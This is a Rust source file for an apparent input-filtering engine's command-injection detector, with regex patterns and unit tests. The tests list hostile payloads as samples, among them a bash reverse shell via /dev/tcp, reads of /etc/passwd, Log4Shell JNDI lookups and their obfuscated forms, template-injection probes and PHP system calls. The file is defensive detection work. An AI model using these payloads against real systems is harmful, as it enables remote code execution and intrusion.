// SPDX-License-Identifier: AGPL-3.0-only
//! Remote code execution: shell commands, code of web languages, templates and serialized objects.

use std::sync::LazyLock;

use rakitra_engine::{Detector, Inspection, Match};
use regex::bytes::RegexSet;

use crate::{TEXT, patterns};

pub struct CommandInjection;

impl Detector for CommandInjection {
    fn inspect(&self, input: &Inspection<'_>) -> Result<Option<Match>, String> {
        input.find(TEXT, |_, value| {
            value.len() > 3
                && (value.len() > 12 || !value.iter().all(|b| b.is_ascii_alphanumeric()))
                && PATTERNS.is_match(value)
        })
    }
}

static PATTERNS: LazyLock<RegexSet> = LazyLock::new(|| {
    patterns(&[
        // A second command. Names that are ordinary words need an argument that is not.
        r"(?:[;|&`\n]|\$\()\s*(?:/[\w./]*/)?(?:wget|curl|nc|ncat|netcat|telnet|bash|sh|zsh|ksh|dash|powershell|pwsh|python[\d.]*|perl|ruby|php\d?|node|chmod|chown|nslookup|dig|ping|certutil|bitsadmin|rm|cp|mv|touch|echo|cat|head|tail|more|less|type|find|ls|dir|id|sleep|kill|sort|tee|xxd|base64|env|sudo|su)\s+(?:-{1,2}[a-z]|/[\w.*?]|https?:|\\\\|\$[\w({]|~/|\d{1,3}\.\d{1,3}\.|\d+\s*(?:$|[;|&`)#]))",
        r"(?:[;|&`]|\$\()\s*(?:/[\w./]*/)?(?:whoami|uname|(?:if|ip)config(?:\s+/?\w+)?|netstat(?:\s+-\w+)?|systeminfo|tasklist|hostname|id|ls|pwd|dir|env|printenv|ps|set|cat\s+[\w./*?-]+|net\s+(?:user|localgroup|view)\b[\w\s/]*|echo\s+[\w'\x22$]+|type\s+[\w%.:\\]+)\s*(?:$|[;|&`)#\n]|\d?>)",
        r"(?:[;|&`\n]|\$\()\s*(?:wget|curl|nslookup|dig|ping|telnet|nc)\s+[\w-]+(?:\.[\w-]+)+",
        r"/(?:usr/(?:local/)?)?s?bin/(?:(?:ba|z|k|c|tc|da|a)?sh|cat|id|ls|nc|ncat|wget|curl|python[\d.]*|perl|php|ruby|whoami|uname|ping|sleep|env|echo|touch|rm|tail|head|find)\b",
        r"\bcmd(?:\.exe)?\s*(?:/[a-z]\s*)*/[ckr]\b",
        r"\bpowershell(?:\.exe)?\s+-\w",
        r"\$\{?ifs\b",
        r"\$\(\s*(?:printf|echo)\s",
        r"%comspec%|%systemroot%",
        r"/dev/(?:tcp|udp)/",
        r"\bnc(?:at)?\s+(?:-\w+\s+)*[\w.]+\s+\d{2,5}\b",
        r"\(\s*\)\s*\{[^}]*;\s*\}\s*;",
        r"\b(?:invoke-expression|invoke-webrequest|downloadstring|frombase64string)\b",
        // PHP
        r"<\?(?:php\b|=)",
        r"\b(?:system|exec|shell_exec|passthru|popen|proc_open|pcntl_exec|assert|call_user_func(?:_array)?|create_function|preg_replace|file_put_contents|file_get_contents|include|require|readfile)\s*\(\s*(?:['\x22]|\$_|base64_decode|chr\s*\()",
        r"\beval\s*\(\s*(?:base64_decode|gzinflate|gzuncompress|str_rot13|\$|stripslashes|chr\s*\(|request)",
        r"\b(?:phpinfo|php_uname|getcwd|phpversion|get_defined_vars)\s*\(\s*\)",
        // ThinkPHP calls the class and method that a parameter names.
        r"\\think\\\w+[/\\]",
        r"\$(?:_(?:get|post|request|cookie|server|files|env|session)|globals)\s*\[",
        r"\bphp://(?:input|filter|fd|memory|temp)|\b(?:expect|phar|zip|compress\.zlib|glob|ogg|rar|ssh2)://|data:(?:text/plain)?;base64,[a-z0-9+/]{4}",
        r"\b(?:allow_url_include|auto_prepend_file|auto_append_file|disable_functions)\s*=",
        // Java
        r"\$\{[^\s}]*\b(?:jndi|ldaps?|rmi|dns|iiop)\s*[:}]",
        r"\$\{\s*(?:::-|(?:lower|upper|env|sys|java|main|ctx|date|bundle)\s*:)",
        r"\bjava\.(?:lang\.(?:runtime|processbuilder|system|class|thread|string)|io\.|net\.(?:url|socket)|util\.scanner)",
        r"\b(?:getruntime|getclass|forname|getdeclaredmethod|newinstance)\s*\(",
        r"\bclass\.module\.classloader|\bclassloader\.(?:resources|urls)",
        r"(?:%|\$|#)\{\s*\(?\s*#|@java\.|#_memberaccess|\bognl\b|\bmemberaccess\b|xwork\.|#context\s*(?:\.\s*get\s*\(|\[\s*['\x22])",
        r"\bT\s*\(\s*java\.|\bfreemarker\.|\bnew\s+(?:java|javax)\.",
        // Templates
        r"\{\{[^}\n]*(?:\d+\s*[*+]\s*['\x22]?\d+|__\w+__|\bself\b[._]|\brequest\s*[.|\[]|\bconfig\b|cycler|joiner|lipsum|constructor|range\s*\(|\battr\s*\(|\bpopen\b|_self\b|\bsystem\b|\bexec\b)",
        r"(?:\$|#|%|\*|@)\{\s*['\x22]?\d+['\x22]?\s*[*+-]\s*['\x22]?\d+['\x22]?\s*\}",
        r"\$\\+[a-z]\{[^}]*\d\s*[*+]\s*\d",
        r"\{\{\s*['\x22]\w*['\x22]\s*\.",
        r"<%=?\s*(?:\d+\s*[*+]\s*\d+|system|exec|file|dir|ienumerable|response|`)",
        r"\b__(?:class|mro|subclasses|globals|builtins|import|base|bases|reduce)__\b",
        r"#set\s*\(\s*\$|\{php\}|\{%\s*(?:import|include|debug|extends)\b|\[\[\s*\$\{",
        // Node, Python, Ruby
        r"\brequire\s*\(\s*['\x22](?:node:)?(?:child_process|fs|net|http|os|vm)['\x22]",
        r"\bchild_process\b|\bprocess\s*\.\s*(?:mainmodule|binding|env\b)",
        r"__proto__|\bconstructor\s*(?:\.|\[\s*['\x22]?)\s*prototype",
        r"_\$\$nd_func\$\$_",
        r"\b(?:os|commands)\s*\.\s*(?:system|popen|exec\w*|getoutput)\s*\(|\bsubprocess\s*\.\s*(?:popen|call|run|check_output)",
        r"\bio\.popen\s*\(|\bkernel\s*\.\s*(?:exec|system|open)|%x[({]",
        // Serialized objects
        r"\bro0ab[a-z0-9+/]{4}|\baced0005[0-9a-f]{4}|\baaeaaad/////|(?-u:\xac\xed\x00\x05)",
        r#"\b[oc]:\d+:"[^"]+":\d+:\{"#,
        r"!!(?:python/(?:object|name|module)|javax?\.|com\.|org\.)|!ruby/(?:object|hash)",
        // Server-side includes
        r"<!--\s*#\s*(?:exec|include|echo|config|printenv|set|fsize|flastmod)\b|<esi:",
    ])
});

#[cfg(test)]
mod tests {
    use super::*;
    use crate::testing::check;

    #[test]
    fn detects_commands_and_code() {
        check(
            &CommandInjection,
            true,
            &[
                "; cat /etc/passwd",
                "x|id",
                "x; whoami",
                "x && ls -la",
                "`id`",
                "$(id)",
                "$(curl http://x.test)",
                "| ping -c 5 127.0.0.1",
                "& ipconfig /all &",
                "; sleep 5",
                "/bin/sh -c id",
                "/usr/bin/id",
                "cmd.exe /c dir",
                "powershell -enc AAAA",
                "cat$IFS/etc/passwd",
                "bash -i >& /dev/tcp/10.0.0.1/80 0>&1",
                "() { :; }; echo vulnerable",
                "<?php system('id'); ?>",
                "<?= `id` ?>",
                "system('id')",
                "eval(base64_decode('x'))",
                "phpinfo()",
                "php://filter/convert.base64-encode/resource=index.php",
                "${jndi:ldap://x.test/a}",
                "${${lower:j}ndi:ldap://x.test/a}",
                "${${::-j}${::-n}di:rmi://x}",
                "class.module.classLoader.resources.context",
                "%{(#a=@java.lang.Runtime@getRuntime())}",
                "T(java.lang.Runtime).getRuntime()",
                "{{7*7}}",
                "{{7*'7'}}",
                "${7*7}",
                "#{7*7}",
                "<%= 7*7 %>",
                "{{''.__class__.__mro__}}",
                "{{config}}",
                "{{request.application}}",
                "require('child_process').exec('id')",
                "__proto__[x]=1",
                "__import__('os').system('id')",
                "rO0ABXNyABFqYXZh",
                "O:8:\"stdClass\":0:{}",
                "!!python/object/apply:os.system",
                "<!--#exec cmd=\"id\"-->",
                "x'|curl a.example.com|'",
                "`ping a.example.com`",
                "$(printf 'di'|rev)",
                "index/\\think\\app/invokefunction",
                "#a=#context.get('x')",
                "$\\A{7*7}",
            ],
        );
    }

    #[test]
    fn accepts_ordinary_text() {
        check(
            &CommandInjection,
            false,
            &[
                "call_user_func",
                "data:;base64,=",
                "a;w&b",
                "salt & pepper; cat & dog",
                "Python | PHP | Ruby",
                "I like bash; it is great",
                "find me at the desk",
                "a; b; c",
                "tom & id card",
                "less is more",
                "{{ user.name }}",
                "{{name}}",
                "${name}",
                "price: $(amount)",
                "$(document).ready",
                "system of a down (live)",
                "the exec (chief) said",
                "please include (if any) notes",
                "java.util",
                "O:1",
                "use `npm install` first",
                "R&D; sales",
                "https://example.com/bin/list",
                "10 > 5",
                "echo chamber",
                "Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7)",
                "constructor",
                "self service & set menu",
                "text/html;q=0.9;v=b3",
            ],
        );
    }
}
